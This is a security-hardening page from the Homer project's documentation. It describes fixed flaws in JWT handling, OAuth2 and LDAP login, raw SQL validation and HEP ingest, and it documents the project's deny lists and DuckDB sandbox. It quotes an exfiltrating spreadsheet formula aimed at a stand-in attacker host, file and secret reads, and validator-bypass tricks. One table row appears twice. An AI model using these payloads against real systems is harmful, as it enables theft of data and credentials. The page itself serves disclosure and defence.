# Security hardening (11.0.282+)

Homer 11.0.282–11.0.284 closes three coordinator security issues. **11.0.313** hardens the node HTTP `/query` API and blocks DuckDB external scanners. This page summarizes **operator impact** and how upgrades stay compatible with existing installs.

## Summary

| Issue | Risk (before) | Fix | Typical upgrade impact |
|-------|----------------|-----|-------------------------|
| Empty `coordinator.jwt.secret` | Protected API routes were **unauthenticated** | JWT middleware always enforced; empty secret → auto-generated persisted secret | Installs with explicit JWT env/config: **no change**. Installs with empty secret: API now requires login or `Auth-Token` |
| Shipped JWT placeholder `change-this-to-a-secure-random-string-in-production` | Anyone who can reach the coordinator can forge an admin token | Placeholder (and `your-secret-token-here`) is ignored; a random secret is generated and persisted. Official Compose no longer sets it | Installs that set their own secret: **no change**. Installs still using the public string: sessions signed with it stop working |
| Example JWT placeholder `change-me-in-production` | Same forgery, through the example generator and `examples/homer-modular.json` (11.0.385, [GHSA-j74q-m2gx-fx2f](https://github.com/sipcapture/homer/security/advisories/GHSA-j74q-m2gx-fx2f)) | That string is ignored too. `homer system --generate-example-config` and the modular example leave the secret empty | Installs with their own secret: **no change**. Installs still using `change-me-in-production`: sessions signed with it stop working |
| Default admin `sipcapture` | Predictable first-login password | No compose hash; random bcrypt at first boot; JWT `must_change_password` until a new password is set | Existing `users` row with sipcapture hash: **login works**, then the UI/API require a password change |
| `POST /api/v4/statistics/query` `rawquery` | Unvalidated SQL passthrough | Same `ValidateRawSQL` rules as `/api/v4/query` | Legitimate `SELECT` / `WITH` / `SHOW` queries: **no change** |
| Node `POST /query` (port+1) | Unauthenticated arbitrary DuckDB SQL / file read | `ValidateRawSQL` always; Bearer auth when `flight_server.auth_token` set; auto-token on non-loopback bind | All-in-one with default `0.0.0.0`: token auto-persisted; coordinator local node gets `token` automatically |
| `sqlite_scan` / external scanners | Authenticated bypass of SQL denylist | Blocked in `ValidateRawSQL` | Legitimate lake `SELECT`s: **no change** |
| `sniff_csv`, unlisted readers, `FROM 'path'` | Authenticated file read past the function denylist | Reader routines blocked by name shape (`read_`, `sniff_`, `parquet_`, `http_`, `iceberg_`, `delta_`, `st_read`, `*_scan`, `*_attach`) plus `getenv` / `duckdb_secrets`; string literals in table position rejected | Legitimate lake `SELECT`s: **no change** |
| Raw SQL that gets past `ValidateRawSQL` | Each new DuckDB reader or path trick reopened host file access | Node query DuckDB runs with `enable_external_access = false`; only lake paths, catalog files and the spill directory are allowed | Standalone nodes: **no change** for lake queries. All-in-one: reads move to the node DuckDB; `search_buffer` rows are copied in for each search. Tiered all-in-one (`storage_policy`) still reads on the writer DuckDB. Opt out with `node.duckdb_sandbox: false` |
| Node `POST /vacuum` `expire_older_than` | SQL injection into `ducklake_expire_snapshots` | Duration is parsed and rendered as integer seconds | `1 hour`, `7 days`, Go durations (`1h`): **no change**. Other values: **400** |
| Agent subscription writes and `DELETE /api/v4/alerts` | Any logged-in user could change capture-agent registrations or wipe stored alerts | `POST`/`PUT`/`DELETE /api/v4/agents/subscriptions` and `DELETE /api/v4/alerts` require admin. `GET` stays authenticated. `POST /api/v4/alerts` stays authenticated so Grafana webhooks keep working | Admin sessions and admin `Auth-Token` (`user_group: admin`): **no change**. Non-admin callers of those writes: **403** |
| HEP `mutual_tls` with empty `cacert` | TLS and HTTPS ingest accepted any client | Those receivers refuse to start until `cacert` is set | `mutual_tls` off, or on with a CA file: **no change**. `mutual_tls` on and `cacert` empty: that receiver does not listen |
| OAuth2 login matched `preferred_username` or email ([GHSA-mfw7-7fpw-5g2h](https://github.com/sipcapture/homer/security/advisories/GHSA-mfw7-7fpw-5g2h)) | An IdP account named `admin` (or any existing Homer username) signed in as that local user, including its admin flag | Login is bound to OIDC `iss`+`sub`. A matching local name requires that account's password once, or an administrator sets the binding. Verified-email linking is opt-in and never applies to admin | OAuth users with an empty binding do not re-enter the old account by name. Password holders link once. Auto-provisioned users need `oauth_issuer` / `oauth_subject` set, or they continue as a new user |
| LDAP login matched the local username ([GHSA-r54q-j824-m947](https://github.com/sipcapture/homer/security/advisories/GHSA-r54q-j824-m947)) | A directory user named `admin` (any case, or with surrounding spaces) could set that local account's password from `PATCH /api/v4/me`, then sign in as the local administrator | The session records `auth_source=ldap` and the user DN. Profile and self-service user updates are rejected before the local lookup. A same name does not copy the local admin flag | LDAP login still works. `PATCH /api/v4/me` for an LDAP session returns **403**. Sessions issued before the upgrade have no `auth_source` and keep the old behavior until they expire (`jwt.expire_hours`) |
| `GET /api/v4/mappings/reset` ([GHSA-gvmg-56c5-x54w](https://github.com/sipcapture/homer/security/advisories/GHSA-gvmg-56c5-x54w)) | A logged-in administrator who opened a cross-site link sent the session cookie. The handler deleted every `mapping_schema` row and restored the stock mappings | Reset is `POST /api/v4/mappings/reset`. Cookie sessions on POST go through the existing CSRF check. The settings UI calls POST | The Reset mappings button works as before. Scripts that called GET must POST. Bearer and `Auth-Token` callers are unchanged apart from the method |
| WebSocket handshakes with the session cookie (`/api/v4/stream/hep`, `/api/v4/games/netris`, `/api/v4/games/netchess`) | A handshake is a GET, so the cookie CSRF check skipped it, and the upgrader accepted any `Origin`. A page on another port or subdomain of the Homer host (any site when `cookie_same_site` is `None`) could open the live HEP stream as the logged-in user and read it | Cookie-authenticated handshakes pass the same `Origin` check as writes: the coordinator's own origin or `cookie_trusted_origins` | The bundled UI: **no change**. `Authorization`, `Auth-Token` and `?access_token=` clients: **no change**. Behind a proxy that rewrites `Host`, set `cookie_trusted_origins` (writes already needed it) |
| `POST /api/v4/imports/pcap` upload size | The 64 MiB limit was checked after the whole upload had been spooled to the temp directory and read into memory. Any logged-in user could fill the disk and memory with one request | The request body is cut at 64 MiB plus form overhead and answered with **413** | Captures up to 64 MiB: **no change** |
| `POST /api/v4/exports` without a shared store | The request body was written to the fixed, world-readable `/tmp/homer-exports` with no size limit, no per-user limit and no expiry. Any logged-in user could fill the disk; other local accounts could read the stored queries or create the directory first | Same limits as the stateless store: 1 MiB request, ten unexpired exports per user (**429**), 24 h expiry. Files are `0600` in a private directory created on first use | Exports under those limits: **no change** |
| `GET /api/v4/auth/oauth2/{provider}/redirect` pending states | The endpoint is public and stored a state per call. A state was removed only by its callback, so abandoned logins, or a client calling the endpoint in a loop, grew coordinator memory until restart. Unused one-time login tokens, link tokens and session revocations were kept the same way | Expired entries are swept on write. Pending states, login tokens and link tokens are capped at 10 000 each; the entry closest to expiry makes room. Revocations are swept at expiry and never evicted earlier | **No change**. Stateless coordinators keep this state in PostgreSQL and already expired it |
| Request bodies had no size limit | The coordinator buffered a JSON body of any size. The login routes (`POST /api/v4/auth/sessions`, `/api/v4/auth/oauth2/token`, `/api/v4/auth/oauth2/link`, `/api/v3/auth`, `/api/v1/auth`) accept a body without authentication, so anyone who could reach the port could make the process allocate memory | Bodies over 8 MiB are refused with `413`, or stop being read at 8 MiB when the client declares no length. `POST /api/v4/imports/pcap` keeps its own 64 MiB limit | **No change** unless a client sends a JSON body over 8 MiB |
| Share and view links expired by the host's timezone | The expiry of an export share link (`/api/v4/share/transactions/export/...`, served without authentication) and of a transaction view link is stored as a UTC wall clock, and was compared with the database's `now()`, which read it in the timezone of the coordinator host. On a host west of UTC an expired link kept working for the length of the UTC offset (8 hours in `America/Los_Angeles`). On a host east of UTC a link expired that much early | The expiry is compared with the coordinator's UTC clock, the same clock that wrote it | **No change**. Links now last exactly their TTL in every timezone |
| OAuth2 login could be finished in another browser | The `state`, the one-time `?token=` and the `?oauth_link=` token were valid for whoever presented them. Someone who authenticated at the IdP as themselves could send the callback or page URL to another person, whose browser then completed that login. With `?oauth_link=` the Homer login page asked the recipient for the local password of the named account (for example `admin`), and a correct password bound the sender's IdP identity to it | `GET .../redirect` sets the HttpOnly cookie `homer_oauth_flow`. The callback, `POST /api/v4/auth/oauth2/token` and `POST /api/v4/auth/oauth2/link` require it. The authorization code is not exchanged for another browser | Login that starts and returns under one hostname: **no change**. Login that starts on one hostname and receives the IdP callback on another fails until both use one hostname or `coordinator.jwt.oauth_browser_binding` is `false` |
| Truncated HEP or protobuf packet stopped the process | The HEP parser read the 6-byte header, the HEPv2 addresses and the protobuf string lengths without checking the packet length. A packet such as the four bytes `HEP3` raised an index-out-of-range panic in the ingest goroutine, which ends the whole process. HEP ingest takes packets from the network without authentication (UDP, TCP, TLS, and `POST /api/hep` on the HTTP ingest port), so one packet stopped capture, and the coordinator with it in a combined deployment | Short packets are refused with an error. The generated protobuf code checks the lengths it reads and no longer recurses on nested groups. A panic in any decoder is turned into an error for that packet | **No change** for valid packets |
| HTTP and WebSocket HEP ingest accepted packets of any size | A HEP packet is at most 65507 bytes, the limit of the UDP and TCP receivers. `POST /api/hep` accepted up to the 64 MiB body limit and the WebSocket receiver had no message limit, and every accepted packet is held in the ingest queue (200 000 entries by default) | The HTTP receiver answers **413** to a packet over 65507 bytes. The WebSocket receivers close a connection that sends a larger message | Senders of valid HEP: **no change** |
| Compressed line-protocol and OTLP bodies were not limited after decompression | The body limit of the line-protocol and OTLP HTTP receivers counted compressed bytes. A few kilobytes of gzip expand to gigabytes, which the receiver read into memory before parsing | The limit applies to the decompressed body. A larger one is answered with **413** | Bodies under the configured limit: **no change** |
| Sessions and API tokens outlived the account | A session is a signed token valid for `coordinator.jwt.expire_hours`, and nothing looked at the account again. A user who was disabled, deleted or demoted, or whose password an administrator had reset after a compromise, kept working with the old rights until the token expired. `Auth-Token` API tokens, which carry the name and admin flag of their creator, kept working indefinitely | Each request checks the local account behind the session: it must exist, be enabled, and be on the session epoch the token was issued for. The epoch (`users.session_epoch`) moves when the password, the admin flag, the enabled flag or the identity-provider link changes. API tokens of a disabled account are refused; those of a deleted or demoted account are switched off and stay listed. Other coordinator replicas follow within 5 seconds | Users whose account is edited that way sign in again. LDAP sessions are not affected (they have no local row). After deleting or demoting an administrator, re-enable their API tokens under Settings → API tokens if automation still needs them |
| Own password and email could be changed with only a session | `PATCH /api/v4/me` and the self-service `PATCH /api/v4/users/{id}` set a new password without asking for the current one, and ended only the session that made the call. Whoever held a session cookie, a bearer token or an `Auth-Token` of the account could set a password of their own and keep the account. An empty password was accepted and stored. A new email could be used the same way where `link_by_email` is on, because the next verified login with that address is attached to the account | Both routes require `current_password` to change the password, or to change the email of an account that is not linked to an identity provider. A password change ends every session of the account and hands the caller a new one. Empty passwords are refused. Administrators still reset any password through the users API; the forced change of the historical default password is unchanged | Scripts that change their own password or email must send `current_password`. The profile page asks for it |
| Password login had no attempt limit | `POST /api/v4/auth/sessions` and `POST /api/v3/auth` checked a password as often as they were called, so anyone who could reach the coordinator could try passwords for a known username without limit. A login for a username that does not exist returned without hashing, in a fraction of the time, which showed which usernames exist | After 10 failed attempts by one client against one username in five minutes, further attempts get **429** with `Retry-After`. A username is limited across all clients at 30 and a client across all usernames at 100. A wrong `current_password` counts the same way. A login for an unknown username takes as long as one for a known username. `coordinator.auth.login_max_failures` changes the number; a negative value removes the limit | Normal logins: **no change**. A script that retries a wrong password in a loop is refused for up to five minutes |
| Password login had no attempt limit | `POST /api/v4/auth/sessions` and `POST /api/v3/auth` checked a password as often as they were called, so anyone who could reach the coordinator could try passwords for a known username without limit. A login for a username that does not exist returned without hashing, in a fraction of the time, which showed which usernames exist | After 10 failed attempts by one client against one username in five minutes, further attempts get **429** with `Retry-After`. A username is limited across all clients at 30 and a client across all usernames at 100. A wrong `current_password` counts the same way. A login for an unknown username takes as long as one for a known username. `coordinator.auth.login_max_failures` changes the number; a negative value removes the limit | Normal logins: **no change**. A script that retries a wrong password in a loop is refused for up to five minutes |
| Export file name taken from the session id | The downloaded file of `POST /api/v4/transactions/export/...` and of a share link is named after the session id, a SIP Call-ID or any text in the export or share request. It was copied into the quoted `filename` of `Content-Disposition` with a quote left in place, so the id could end the parameter and add its own, such as `filename*=` with another name and extension for the file a share-link visitor saves | Only letters, digits, `.`, `-` and `_` of the id are kept in the name | File names of ids with other characters use `_` in their place |
| Node Airport token compared with `==` | The Bearer token of the node's Airport Flight service (`node.flight_server.auth_token`) was compared with Go's string equality, which stops at the first different byte, while the node's HTTP `/query` and Flight SQL checks already compare in constant time | The Airport check uses the same constant-time comparison | **No change** |
| `GET /api/v4/mcp/llm/status` showed the provider address to every user | The status of the AI search helper returned `base_url`, often an internal address, and after a failed check the error text with that address and the provider's answer. Every call by any logged-in user made the coordinator contact the provider with its API key, and the whole answer was read into memory | Only an administrator's request contacts the provider and gets `base_url` and `detail`. At most 2 KiB of the answer is read. Other users get `enabled`, `provider`, `model` and `key_configured`, which the search panel uses | Scripts that read `reachable` or `base_url` need an administrator token |
| SIPREC receiver kept a session for every INVITE (`ingest.siprec`, off by default) | The receiver answers any host that can reach its SIP port and kept a session, with a copy of the recording metadata, for every Call-ID until a BYE arrived. INVITEs never followed by a BYE grew the process without bound. A re-INVITE rewrote the stored session while other handlers read it without the lock, and a request without Call-ID or From made a handler call a method on a nil header | At most `ingest.siprec.max_sessions` sessions (default 10000) are kept; a new one over the limit gets `503` with `Retry-After`. On a full table, sessions idle for 24 hours are dropped. INVITE bodies over 256 KiB get `413`. A re-INVITE stores a new session value. An INVITE without Call-ID or From is refused | Deployments with more than 10000 concurrent recording sessions must raise `max_sessions` |
| Raw SQL accepted every `PRAGMA` (`POST /api/v4/query`, statistics `rawquery`, FlightSQL, Lua `homer.sql`) | In DuckDB `PRAGMA` is also how settings are changed. Any logged-in user could run `PRAGMA memory_limit='64MB'` or `PRAGMA threads=1`, which hold for the whole node until it restarts, and `PRAGMA enable_profiling` with `PRAGMA profiling_output='<path>'`, after which each query on that connection writes a profile to the path. With `node.duckdb_sandbox=false` that overwrites any file the node can write, such as the catalog; with the sandbox on, every later query on the connection fails | Only `PRAGMA` statements that report catalog or build information are accepted, and never in the assignment form | Raw SQL that changed DuckDB settings through `PRAGMA` now gets `400`. Set node resources in the configuration (`storage.ducklake.tuning.memory_limit`, `storage.ducklake.tuning.threads`). `PRAGMA database_list` is rejected too; use `SHOW DATABASES` |
| Raw SQL reached the DuckLake catalog database, engine credentials and lake maintenance (`POST /api/v4/query`, statistics `rawquery`, search `select`/`group_by`/`order_by`, FlightSQL) | The SQL validator blocks keywords and a list of functions. Any logged-in user could still: read every table of the catalog database as `__ducklake_metadata_<lake>.<table>` and run any statement in it with `SELECT * FROM postgres_execute(...)` (with a PostgreSQL catalog that is the PostgreSQL database, so also the Homer settings when they share it); read the catalog DSN with its password from `PRAGMA database_list` and `duckdb_databases()`; read the S3 keys of the node from `current_setting('s3_secret_access_key')`, `duckdb_settings()` and `pg_settings`; and run DuckLake maintenance as a `SELECT` (`ducklake_expire_snapshots`, `ducklake_delete_orphaned_files`, `ducklake_set_option`, `homer_lake.set_option(...)`). The DuckDB sandbox does not cover any of this: it limits files and URLs. With `node.duckdb_sandbox=false`, a table name was also opened as a file when quoted (`FROM "/etc/homer/homer.json"`), dotted (`FROM secret.csv`) or given to `DESCRIBE`, `SHOW`, `SUMMARIZE`, `TABLE` and `PIVOT` | The validator refuses the catalog database name, the database-scanner functions, every DuckLake function that is not read-only, the engine switches, the settings and database-path functions, and file-like table names in every relation position. A test lists the table functions of the node's DuckDB and fails when one is neither refused nor reviewed | Rotate the S3 keys and the catalog database password if untrusted accounts could log in (checklist item 13). Raw SQL that used `current_setting`, `duckdb_settings()`, `duckdb_databases()` or `PRAGMA database_list` now gets `400` |
| Query errors carried the catalog connection string (node `POST /query`, FlightSQL, `POST /api/v4/query`) | When a PostgreSQL DuckLake catalog is unreachable (restart, failover, network), DuckDB fails every query with `Unable to connect to Postgres at "postgresql://user:password@host/db"`. The node returned that text to the caller and wrote it to its log, and the coordinator passes a failed `POST /api/v4/query` on as `Query failed: <error>`, so a logged-in user who ran a query during the outage received the catalog password | Credentials are removed from query errors before they are returned or logged: the user and password of a `scheme://user:password@host` URL and the value of `password=` in a libpq string. Host, port and database stay | None |
| CSV export of search results ran as spreadsheet formulas (UI, results table → Export CSV) | Search results are SIP headers and payloads written by whoever sent the packet. A cell starting with `=`, `+`, `-` or `@`, such as a From header of `=HYPERLINK("http://attacker/?"&A1,"x")`, was exported as is, and a spreadsheet runs it as a formula when the analyst opens the file | Cells that start with a formula character get a leading `'`, which makes the spreadsheet show them as text. Phone numbers and plain numbers (`+4915112345678`, `-12.5`) are left as they are | None |
| LDAP login name was pasted into the bind DN (`coordinator.ldap.anonymous=true` with `user_dn`) | The `user_dn` template was filled with the login name as typed. The name `svc,ou=services` in `uid=%s,ou=people,dc=example,dc=com` binds `uid=svc,ou=services,ou=people,...`, an entry of another branch than the one the template names, so an account that the template was meant to keep out could log in with its own password | The login name is escaped as one DN attribute value | None |
| `oauth_error` in a link showed its text as a Homer notice (UI) | The UI showed the `oauth_error` query parameter in a toast as is, so a link to the Homer page could present any text as a message from Homer | The text is shown after `OAuth2 login failed:`, on one line, without control or direction characters, cut at 200 characters | None |
| SIPREC answer repeated a carriage return from the offer (`ingest.siprec`) | The SDP parser split lines on LF only. A lone CR inside `a=label:` stayed in the value and was copied into the SDP answer and into the stored message, where a reader that takes CR as a line break sees an extra line. Found by fuzzing the parser | A lone CR ends a line. Fuzz tests cover the SDP and the recording-metadata parsers | None |
| The SQL validator read a statement differently than DuckDB (every raw SQL path: `POST /api/v4/query`, statistics `rawquery`, search `select`/`group_by`/`order_by`, FlightSQL, MCP, Lua `homer.sql`) | The validator has its own lexer. In six places it ended a string, a name or a comment somewhere else than DuckDB, and what lay in between was run without being checked: a name with `$` in it (`1 AS x$$, <anything>, 2 AS y$$` was taken for one string), a dollar-quoted string with non-ASCII text (its end was counted in bytes; the same bug made the validator panic on some statements), a `--` comment ended by a carriage return, a block comment inside a block comment, an escape string (`e'\''`, also when it goes on in a second string on the next line), and a zero-width space, word joiner or byte order mark between a function name and `(`. Any logged-in user could call every blocked function this way, in all earlier versions: a test on a node with the sandbox on returned the S3 secret key | The lexer follows DuckDB's rules for these cases. Characters with no place in SQL are refused outside quotes: control characters, the Unicode spaces DuckDB may or may not turn into a space, and other non-letters. Text that is not UTF-8 or holds a NUL is refused, and so is a string, quoted name or comment without its end (in a `select`/`group_by`/`order_by` fragment it took in the rest of the generated statement). Names are compared after case folding in both directions (`K`, `ſ`, `ı`). A test asks DuckDB for the parse tree of generated statements and fails when a statement the validator accepts calls a blocked function or reads a file | Raw SQL with a no-break space or another Unicode space outside quotes now gets **400**: replace it with a plain space. See also item 13 of the upgrade checklist |
| A panic in a gRPC handler ended the process (FlightSQL on the coordinator and on the node, Airport Flight) | grpc-go does not recover from a panic in a handler. The SQL validator could be made to panic by one statement (previous row), and on the FlightSQL ports that stopped the coordinator or the node with every query and the ingest running in it | The gRPC servers recover: the call fails with `Internal`, the panic and its stack go to the log | None |
| HEP receive counters were updated by several threads without a lock (HEP over UDP, TCP, TLS, HTTP and WebSocket) | Each listener keeps one batch of packet sizes for the `homer_hep_packets_received` family of metrics. The UDP, TCP and TLS servers run an event loop per core and the HTTP servers a goroutine per connection, and all of them appended to that batch at once. Counts were lost or doubled, and a slice appended to by two threads is not memory-safe in Go: the process that takes HEP from the network without authentication could write outside the batch. `go test -race` reports it in `TestTLSServerConcurrentConnections` | A batch is guarded by a mutex. Event loops use separate batches (by file descriptor), so the mutex is uncontended: UDP throughput with 16 senders went from 0.85 to 1.09 Mpps in `BenchmarkUDPMpps`. A batch that does not fill up is counted after one second; before, up to 127 packets stayed out of the counters until more traffic came | None |
| A user who closed the live stream could end the ingest process (`GET /api/v4/stream`, node `/stream`) | The live HEP stream broker took its list of subscribers, released the lock and then sent the packet to each of them. A subscriber that left in between had a closed channel, and in Go a send on a closed channel panics. The send runs in the HEP ingest worker, where nothing recovers, so the process exited with `panic: send on closed channel`. It needs traffic and a subscriber leaving at the same moment: closing the Live tab under load was enough, and a logged-in user who opens and closes the stream in a loop hits it within seconds. The stream is on by default | The send and the close happen under the subscriber's mutex; a subscriber that left is skipped | None |
| A HEP sender could make the ingest create any number of tables (HEP listeners, protobuf encoding) | The protocol type of a packet selects its table, `hep_proto_<type>_default`, which is created in the lake on the first packet together with two buffer tables and a batch of `batch_size` rows. HEPv3 has one byte for the type, but a packet that is neither HEPv1/v2 nor HEPv3 is read as protobuf (`ingest.hep.protobuf_enable`, on by default), where the type has 32 bits. The listeners need no authentication, so anyone who reaches the HEP port could fill the catalog with millions of tables and the process with their buffers | A packet with a protocol type above 255 is refused as a decode error | None. A sender that uses the protobuf encoding with a protocol type above 255 is dropped (HEPv3 cannot carry such a type) |
| A HEP sender could grow the ingest process without limit (HEP listeners) | Storage cached the text of every capture node ID and the `data_extra` text of every HEP version and protocol type it saw, forever. The node ID has 32 bits in HEPv3 and the version 32 bits in the protobuf encoding, and both come from the packet: a sender who counts through them adds an entry per packet until the process is killed. Two versions that differ above bit 15 also shared one cached text | The caches stop at 4096 entries; further values are built per packet. Versions and types above 16 bits are not cached | None |

GitHub Security Advisories: [GHSA-rqcc-94gv-wjm9](https://github.com/sipcapture/homer/security/advisories/GHSA-rqcc-94gv-wjm9), [GHSA-6xp5-7rcx-xfgx](https://github.com/sipcapture/homer/security/advisories/GHSA-6xp5-7rcx-xfgx), [GHSA-f46q-3v67-fmm4](https://github.com/sipcapture/homer/security/advisories/GHSA-f46q-3v67-fmm4), [GHSA-rm5w-rqr7-2h54](https://github.com/sipcapture/homer/security/advisories/GHSA-rm5w-rqr7-2h54), [GHSA-4687-q698-mccv](https://github.com/sipcapture/homer/security/advisories/GHSA-4687-q698-mccv), [GHSA-263f-5xrw-c34r](https://github.com/sipcapture/homer/security/advisories/GHSA-263f-5xrw-c34r), [GHSA-c5mq-r27x-v29v](https://github.com/sipcapture/homer/security/advisories/GHSA-c5mq-r27x-v29v), [GHSA-q7c2-m23h-43g9](https://github.com/sipcapture/homer/security/advisories/GHSA-q7c2-m23h-43g9), [GHSA-9crr-mrfj-hjxr](https://github.com/sipcapture/homer/security/advisories/GHSA-9crr-mrfj-hjxr), [GHSA-9r5f-8f6c-8pff](https://github.com/sipcapture/homer/security/advisories/GHSA-9r5f-8f6c-8pff), [GHSA-2v9j-m2v3-x9qr](https://github.com/sipcapture/homer/security/advisories/GHSA-2v9j-m2v3-x9qr), [GHSA-gvmg-56c5-x54w](https://github.com/sipcapture/homer/security/advisories/GHSA-gvmg-56c5-x54w).

---

## JWT secret (`coordinator.jwt.secret`)

**Before:** When the signing secret was empty, JWT middleware was not registered and handlers skipped validation — every protected route was open.

**After:**

1. **Non-empty secret in config or env** — unchanged (recommended for production).
2. **Empty secret** — on coordinator startup Homer generates a random secret, writes **`/.homer_jwt_secret`** beside `coordinator.settings_db_path` (mode `0600`), and reuses it on restart so sessions stay valid.
3. Protected routes under `/api/v1`, `/api/v3`, and `/api/v4` **always** require authentication (JWT cookie/Bearer, or valid **`Auth-Token`** when `api_settings.enable_token_access` is true).

```json
"coordinator": {
  "settings_db_path": "/var/lib/homer/homer_settings.duckdb",
  "jwt": {
    "secret": "use-a-long-random-string-at-least-32-bytes",
    "expire_hours": 24
  }
}
```

Environment: `HOMER_COORDINATOR_JWT_SECRET`.

**Docker Compose** (`examples/docker/docker-compose.yaml`) does **not** set `HOMER_COORDINATOR_JWT_SECRET`. Homer generates a random key and persists **`.homer_jwt_secret`**. The old public values `change-this-to-a-secure-random-string-in-production` (11.0.364+, [GHSA-9crr-mrfj-hjxr](https://github.com/sipcapture/homer/security/advisories/GHSA-9crr-mrfj-hjxr)) and `change-me-in-production` (11.0.385, [GHSA-j74q-m2gx-fx2f](https://github.com/sipcapture/homer/security/advisories/GHSA-j74q-m2gx-fx2f)) are ignored. The node placeholder `your-secret-token-here` is ignored the same way; a non-loopback bind persists **`.homer_node_auth_token`**. Set your own long random values when you want to pin them.

---

## Bootstrap admin password (`coordinator.auth`)

**Before:** Internal auth normalization injected a fixed SHA-256 hash for cleartext password **`sipcapture`**.

**After:**

| Config | First startup (no `users` row) | Existing `users` row |
|--------|--------------------------------|----------------------|
| Explicit `admin_password_hash` or env | Uses configured hash | Unchanged if row already has a password |
| Empty hash | Random password generated; **logged once** at startup | Unchanged if row already has a password |
| Docker examples | Hash omitted; random password in coordinator logs | Existing sipcapture hash in `users`: login then **forced password change** |

**How to read the Docker password (fresh volume):**

```bash
docker compose -f examples/docker/docker-compose.yaml logs homer 2>&1 | grep bootstrap_password
# or: docker logs <homer-container> 2>&1 | grep bootstrap_password
```

The warning looks like `generated one-time bootstrap admin password` with field
`bootstrap_password`. It is printed only on first insert of the admin row, not
on later restarts. See [examples/docker/README.md](../examples/docker/README.md#first-login).

Legacy SHA-256 rows from **migrated homer-app users** still authenticate. The well-known **`sipcapture`** digest still logs in, but the session is limited to `GET/PATCH /api/v4/me` and logout until the password is changed. `--reset-admin-password` still refuses that digest as a *new* hash.

**Wizard:** empty admin password field → random password (bcrypt in JSON) shown once after save.

**Recovery:** `homer --config-path … --reset-admin-password` still requires explicit `admin_password_hash` (SHA-256 hex) in config or env.

See [AUTH_LDAP_AND_OAUTH.md](./AUTH_LDAP_AND_OAUTH.md#internal-duckdb-authentication) and [COORDINATOR.md](./COORDINATOR.md#auth).

---

## Statistics SQL (`POST /api/v4/statistics/query`)

**Before:** `rawquery` in the request body was passed to FlightSQL without validation.

**After:** Each `rawquery` is validated with the same rules as `POST /api/v4/query`:

- Allowed statement starts: `SELECT`, `WITH`, `SHOW`, `DESCRIBE`, `EXPLAIN`, `PRAGMA`
- `PRAGMA` is limited to the statements that only report something: `database_size`, `show_databases`, `show_tables`, `show_tables_expanded`, `table_info(<table>)`, `storage_info(<table>)`, `functions`, `collations`, `metadata_info`, `platform`, `user_agent`, `version`. A `PRAGMA` that sets a value (`PRAGMA memory_limit='64MB'`, `PRAGMA profiling_output='<path>'`) is rejected, and so is `PRAGMA database_list`, whose `file` column is the catalog DSN
- The DuckLake catalog database (`__ducklake_metadata_<lake>`) cannot be named. With a PostgreSQL catalog it is the whole PostgreSQL database
- Functions that run a statement in an attached database are blocked: every `postgres_*`, `mysql_*` and `sqlite_*` function and any name ending in `_execute` or `_query`
- DuckLake functions are blocked unless they only report something (`ducklake_snapshots`, `ducklake_table_info`, `ducklake_list_files`, `ducklake_table_changes`, `ducklake_table_insertions`, `ducklake_table_deletions`, `ducklake_options`, `ducklake_settings`, `ducklake_current_snapshot`, `ducklake_last_committed_snapshot`). The catalog form (`homer_lake.expire_snapshots()`, `homer_lake.set_option(...)`) is blocked the same way. Time travel with `AT (VERSION => n)` is unchanged
- Engine switches are blocked: `checkpoint`, `force_checkpoint`, `enable_logging`, `disable_logging`, `truncate_duckdb_logs`, `enable_profiling`, `disable_profiling`, `load_aws_credentials`, `pg_clear_cache`, `sleep_ms`
- Settings and database paths are blocked, because they hold the S3 keys and the catalog DSN: `current_setting`, `duckdb_settings`, `pg_settings`, `duckdb_databases`, `which_secret`. `SHOW DATABASES` lists the names
- A table name that DuckDB would open as a file is rejected, quoted or not: `"/data/x.parquet"`, `"/etc/homer/homer".json`, `secret.csv`. The same holds after `DESCRIBE`, `SHOW`, `SUMMARIZE`, `TABLE`, `PIVOT` and `UNPIVOT`, which take a relation like `FROM` does
- The statement is read the way DuckDB reads it: `$` continues a name (`x$$` opens no string), `e'...'` takes backslash escapes, a `--` comment ends at a carriage return too, block comments nest. Outside quotes, control characters, Unicode spaces (no-break space, zero-width space, byte order mark and the like) and other non-letters above ASCII are rejected; text that is not UTF-8 or holds a NUL is rejected anywhere, and so is a string, quoted name or comment that is not closed
- No semicolons (multi-statement blocked)
- Blocked DML/DDL keywords and dangerous functions (token-aware: keywords inside string literals / Call-IDs are ignored; real `CALL` / `DELETE` identifiers remain blocked)
- External scanners blocked: `sqlite_scan`, `postgres_scan`, `mysql_scan`, `iceberg_scan`, `delta_scan`, `spatial_scan` (11.0.313+)
- File and network readers are blocked by name shape, not only by an exact list (11.0.362+, [GHSA-c5mq-r27x-v29v](https://github.com/sipcapture/homer/security/advisories/GHSA-c5mq-r27x-v29v)): a call whose name starts with `read_`, `sniff_`, `parquet_`, `http_`, `iceberg_`, `delta_`, or `st_read`, or ends with `_scan` or `_attach`. That covers `sniff_csv`, `parquet_scan`, `read_json_objects`, `arrow_scan`, `sqlite_attach`, and the same class of routine. `getenv` and `duckdb_secrets` are blocked too.
- A string literal used as a table is rejected (`SELECT * FROM 'file.parquet'`, including parenthesized, comma-joined, escape-string, and dollar-quoted forms). DuckDB replacement scans open that path as a file. String literals in `WHERE`, `VALUES`, and select-list expressions are unchanged.

Invalid SQL returns **400** with `SQL validation failed`. Grafana-style read-only panels using single `SELECT` statements continue to work.

See [LINE_PROTOCOL.md](./LINE_PROTOCOL.md) (Statistics API section).

---

## Node DuckDB sandbox

`ValidateRawSQL` is a denylist: it has to know every DuckDB routine and syntax that opens a file. The sandbox is the second layer. DuckDB itself refuses the access, whatever SQL reaches it.

When the node opens its query DuckDB (startup and every catalog reconnect), it loads its extensions, creates secrets and attaches the volumes, then:

1. turns off extension autoinstall, autoload and community extensions;
2. sets `allowed_directories` to every volume `path`, the `DATA_PATH` stored in each catalog, and the spill `temp_directory`;
3. sets `allowed_paths` to the SQLite catalog files (`catalog.sqlite`, `-wal`, `-shm`), never their directory, since `homer_settings.duckdb` often sits next to them;
4. sets `enable_external_access = false`.

From then on `read_text('/etc/passwd')`, `FROM '/path'`, `COPY ... TO`, `ATTACH`, `INSTALL`/`LOAD`, `EXPORT DATABASE` and URLs outside the lake fail with a DuckDB permission error. DuckDB does not let SQL turn external access back on, or widen the allow lists or `temp_directory`, while the instance runs.

**Fallback:** right after applying it, the node reads each lake's catalog and one row of one table. If DuckDB denies that, or DuckDB does not recognise a remote volume prefix (its `httpfs` / `azure` extension is not loaded), the node reopens DuckDB without the sandbox and logs `Node: DuckDB sandbox could not be applied`. Search keeps working; please report the log line.

